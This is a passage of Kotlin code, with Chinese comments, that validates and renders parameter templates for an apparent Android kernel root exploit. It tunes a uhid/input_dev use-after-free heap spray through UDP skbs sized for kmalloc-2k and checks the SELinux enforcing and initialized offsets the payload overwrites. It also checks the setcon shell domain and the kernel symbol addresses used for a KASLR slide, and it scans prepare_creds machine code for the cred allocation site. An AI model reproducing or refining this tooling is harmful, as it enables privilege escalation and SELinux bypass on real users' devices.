        // selinux_state 头 4 字节：enforcing / initialized 的字节偏移
        val enf = need("selinux_enforcing_off")
        val ini = need("selinux_initialized_off")
        if (enf < 0 || enf > ini || ini >= 4) p.add("selinux enforcing/initialized offsets look wrong")
        /* 内核家族断言：v6.4 移除了 checkreqprot，initialized 由 +2 前移到 +1。
         * 两者对不上说明这份档是从别的家族抄来的（历史上 templates/6.12、6.18）
         * 或没按本内核重标定 —— 直接用会写错字节。 */
        run {
            val rel = unquote(m["release"] ?: "")
            val parts = rel.substringBefore('-').split('.')
            val kmaj = parts.getOrNull(0)?.toIntOrNull()
            val kmin = parts.getOrNull(1)?.toIntOrNull()

            if (kmaj != null && kmin != null) {
                val want = if (kmaj < 6 || (kmaj == 6 && kmin < 4)) 2L else 1L
                if (ini != want)
                    p.add("selinux_initialized_off must be " + want + " for " + rel + " (got " + ini + ")")
            }
        }

        // cap 位图必须与 cap_last_cap 自洽
        val last = need("cap_last_cap")
        inRange("cap_last_cap", last, 1, 62)
        val mask = need("cap_full_mask")
        if (last >= 1 && last <= 62 && mask != (1L shl (last.toInt() + 1)) - 1) {
            p.add("cap_full_mask must be (1 << (cap_last_cap + 1)) - 1")
        }

        // uhid oracle 的槽位下标按 4 字节步进
        val waitq = need("uhid_waitq_self")
        val serial = need("uhid_serial_read_base_off")
        if (serial > waitq) p.add("uhid_serial_read_base_off is past uhid_waitq_self")
        else if ((waitq - serial) % 4L != 0L) p.add("uhid_waitq_self - uhid_serial_read_base_off must be a multiple of 4")
        val workerOff = need("uhid_worker_off")
        val workerFunc = need("uhid_worker_func_off")
        if (workerFunc < workerOff || workerFunc < serial) p.add("uhid_worker_func_off sits before its anchors")
        else if ((workerFunc - serial) % 4L != 0L) p.add("uhid_worker_func_off - uhid_serial_read_base_off must be a multiple of 4")

        // 9.419：几何关系（与模板无关，重算后必须仍成立）
        val outqOff = need("uhid_outq_off")
        val headOff = need("uhid_waitq_head_off")
        if (outqOff - headOff != 4L) {
            p.add("uhid_waitq_head_off must be uhid_outq_off - 4 (got " + headOff + " vs " + outqOff + ")")
        }
        if (waitq >= headOff) p.add("uhid_waitq_self must sit before uhid_waitq_head_off")
        val wgap = workerFunc - workerOff
        if (wgap < 8L || wgap > 96L) {
            p.add("uhid_worker_func_off must sit 8..96 bytes past uhid_worker_off (got " + wgap + ")")
        }

        // spray 预算
        inRange("spray_pairs", need("spray_pairs"), 1, 64)
        val sprayLen = need("spray_len")
        inRange("spray_len", sprayLen, 256, 65_536)
        inRange("input_dev_size", devSize, 1, 4_096)
        if (udpSpray) {
            /* UDP 模式：payload 把 spray_len 当作 UDP 包长，48 字节头之后才放 input_dev。 */
            if (sprayLen + 48 < devSize) p.add("spray_len + 48 must be at least input_dev_size (UDP spray)")
            /* 约束 B：skb 数据区必须落进 kmalloc-2k，否则 spray 永远填不满被释放的
             * input_dev 槽位。分配尺寸 =
             *     SKB_DATA_ALIGN(spray_len + 4 ipopt + 8 udp + 20 ip) + SKB_DATA_ALIGN(sizeof(skb_shared_info))
             * 6.1/6.6 arm64 的 sizeof(skb_shared_info) = 384（由实测边界反解：6.6 的
             * spray_len=1584 落 2k，6.1 的 1664 落 4k）。
             *
             * 6.1 的档曾只验约束 A（1664+48=1712 >= 1608）而漏了这条，于是
             * 1712 对齐后 + 384 = 2112 > 2048，65/65 个 skb 全落 kmalloc-4k，
             * reclaim 永远 miss（PJX110 6.1.118 实测 own2k=0 own4k=65）。 */
            val skbData = (((sprayLen + 32 + 63) / 64) * 64) + 384
            if (skbData > 2048) {
                val cls = if (skbData <= 4096) "kmalloc-4k" else "a larger cache"
                val maxLen = 2048 - 384 - 32
                p.add(
                    "spray_len " + sprayLen + " puts the skb data area at " + skbData +
                        " bytes (" + cls + "); the reclaim needs kmalloc-2k, so it can never" +
                        " hit the freed input_dev slot (max spray_len for kmalloc-2k is " +
                        maxLen + ")",
                )
            }
        } else if (sprayLen < devSize) {
            p.add("spray_len must be at least input_dev_size")
        }
        val skb = need("spray_skb_req")
        if (skb != 0L && (skb < sprayLen || skb > 8192)) p.add("spray_skb_req must be 0, or between spray_len and 8192")
        inRange("spray_burst_min", need("spray_burst_min"), 32, 65536)
        inRange("spray_burst_step", need("spray_burst_step"), 8, 4096)
        inRange("spray_wait_ms", need("spray_wait_ms"), 0, 5000)
        inRange("spray_hold_wait_ms", need("spray_hold_wait_ms"), 0, 10000)
        inRange("spray_fill", need("spray_fill"), 1, 4096)
        inRange("spray_trigger_rounds", need("spray_trigger_rounds"), 1, 16)
        inRange("spray_respray_rounds", need("spray_respray_rounds"), 1, 64)
        inRange("spray_cpu", need("spray_cpu"), 0, 63)

        // SELinux 域：payload 直接把它丢给 setcon
        val dom = text("selinux_shell_domain")
        if (dom.isNotEmpty()) {
            val body = if (dom.length > 7) dom.substring(4, dom.length - 3) else ""
            val okDomain = dom.length >= 8 && dom.startsWith("u:r:") && dom.endsWith(":s0") &&
                body.all { it.isLetterOrDigit() || it == 46.toChar() || it == 95.toChar() }
            if (!okDomain) p.add("selinux_shell_domain must look like u:r:<name>:s0")
        }

        // binder 取包名：三个 txn 号要么全给，要么全不给
        val lib = unquote(m["pm_binder_lib"] ?: "").trim()
        val svc = unquote(m["pm_service"] ?: "").trim()
        val iface = unquote(m["pm_interface"] ?: "").trim()
        val txnApp = num("pm_txn_get_application_info") ?: 0L
        val txnPkg = num("pm_txn_get_package_info") ?: 0L
        val pmUser = num("pm_user_id") ?: 0L
        if (lib.isNotEmpty() || svc.isNotEmpty() || iface.isNotEmpty() || txnApp != 0L || txnPkg != 0L) {
            if (lib.isEmpty() || svc.isEmpty() || iface.isEmpty()) {
                p.add("pm_binder_lib / pm_service / pm_interface must all be set")
            }
            if (txnApp < 1 || txnApp > 0xffff) p.add("pm_txn_get_application_info must be 1..65535")
            if (txnPkg < 1 || txnPkg > 0xffff) p.add("pm_txn_get_package_info must be 1..65535")
            if (pmUser < 0 || pmUser > 999) p.add("pm_user_id must be 0..999")
        }

        // 符号地址是 payload 直接用的绝对地址，缺一个都跑不到 slide
        for (k in SYM_KEYS.keys) {
            if ((num(k) ?: 0L) == 0L) p.add("symbol address missing: " + k)
        }
        for (k in REQUIRED_STRINGS) text(k)

        return p.distinct()
    }

    // ---- 模板文本 <-> (key, token) 表 -----------------------------------------------

    private class Entry(val key: String, val token: String, val start: Int, val end: Int)

    private fun unquote(raw: String): String {
        val t = raw.trim()
        if (t.length >= 2 && t[0] == 34.toChar() && t[t.length - 1] == 34.toChar()) {
            return t.substring(1, t.length - 1)
        }
        return t
    }

    /**
     * 扫出模板里所有 `"key": <token>`，token 是带引号的字符串或数字。
     * 手写扫描而不是正则：payload 的 JSON 缩进固定，扫描比一路转义的正则更好读。
     */
    private fun entries(text: String): List<Entry> {
        val list = ArrayList<Entry>()
        var i = 0
        while (i < text.length) {
            val open = text.indexOf(34.toChar(), i)
            if (open < 0) break
            val close = text.indexOf(34.toChar(), open + 1)
            if (close < 0) break
            val key = text.substring(open + 1, close)
            var j = close + 1
            while (j < text.length && text[j].isWhitespace()) j++
            if (j >= text.length || text[j] != 58.toChar()) {
                i = close + 1
                continue
            }
            j++
            while (j < text.length && text[j].isWhitespace()) j++
            val start = j
            var end = -1
            if (j < text.length && text[j] == 34.toChar()) {
                var k = j + 1
                while (k < text.length) {
                    val c = text[k]
                    if (c == 92.toChar()) k += 2
                    else if (c == 34.toChar()) {
                        k++
                        break
                    } else {
                        k++
                    }
                }
                end = k
            } else {
                var k = j
                while (k < text.length && isNumChar(text[k])) k++
                end = k
            }
            if (end > start) {
                list.add(Entry(key, text.substring(start, end), start, end))
                i = end
            } else {
                i = close + 1
            }
        }
        return list
    }

    private fun isNumChar(c: Char): Boolean =
        c.isDigit() || c.code == 45 || c.code == 120 || c.code == 88 ||
            (c.code in 97..102) || (c.code in 65..70)

    /** 只替换 [next] 里给出的键的 token，其余字节（缩进、换行、引号风格）原样保留。 */
    private fun render(template: String, next: Map<String, String>): String {
        if (next.isEmpty()) return template
        val sb = StringBuilder(template.length + 64)
        var cursor = 0
        for (e in entries(template)) {
            val token = next[e.key] ?: continue
            sb.append(template, cursor, e.start)
            sb.append(token)
            cursor = e.end
        }
        sb.append(template, cursor, template.length)
        return sb.toString()
    }

    private fun numOf(token: String): Long? {
        val t = unquote(token)
        if (t.isEmpty()) return null
        val neg = t[0] == 45.toChar()
        val body = if (neg) t.substring(1) else t
        if (body.isEmpty()) return null
        val hex = body.length > 2 && body[0] == 48.toChar() && (body[1] == 120.toChar() || body[1] == 88.toChar())
        // 符号地址是内核态指针（0xffffffc0... ），按有符号 Long 读会溢出，必须用无符号解析。
        val v = try {
            if (hex) {
                val b = body.substring(2)
                try {
                    java.lang.Long.parseLong(b, 16)
                } catch (e2: NumberFormatException) {
                    java.lang.Long.parseUnsignedLong(b, 16)
                }
            } else {
                java.lang.Long.parseLong(body, 10)
            }
        } catch (e: NumberFormatException) {
            return null
        }
        return if (neg) -v else v
    }


    /**
     * `prepare_creds` 里第一条 BL 到 kmem_cache_alloc 家族，它的返回地址就是 cred 分配点，
     * payload 只拿低 21 位做对照（同一 2 MiB 段内地址低 21 位不变）。
     * 实测 g554929766a0d：BL 在 0xffffffc080238454，返回 0xffffffc080238458，低 21 位 = 0x38458。
     */
    private fun credAllocSite(image: ByteArray, base: Long, symbols: Map<String, Long>): Int {
        val fn = symbols["prepare_creds"] ?: symbols["prepare_kernel_cred"] ?: return 0
        val alloc = HashSet<Long>()
        for (n in ALLOC_SYMS) {
            val v = symbols[n] ?: 0L
            if (v != 0L) alloc.add(v)
        }
        if (alloc.isEmpty()) return 0
        val limit = minOf(nextSymbolAfter(symbols, fn), fn + 0x4000)
        var pc = fn
        while (pc + 4 <= limit) {
            val fo = pc - base
            if (fo < 0 || fo + 4 > image.size) return 0
            val w = image.u32le(fo.toInt())
            if ((w and -0x04000000) == -0x6C000000) {
                val off = ((w shl 6) shr 4).toLong()
                if (alloc.contains(pc + off)) return ((pc + 4) and 0x1FFFFF).toInt()
            }
            pc += 4
        }
        return 0
    }

    private fun nextSymbolAfter(symbols: Map<String, Long>, addr: Long): Long {
        var best = Long.MAX_VALUE
        for (v in symbols.values) if (v > addr && v < best) best = v
        return if (best == Long.MAX_VALUE) addr + 0x4000 else best
    }
}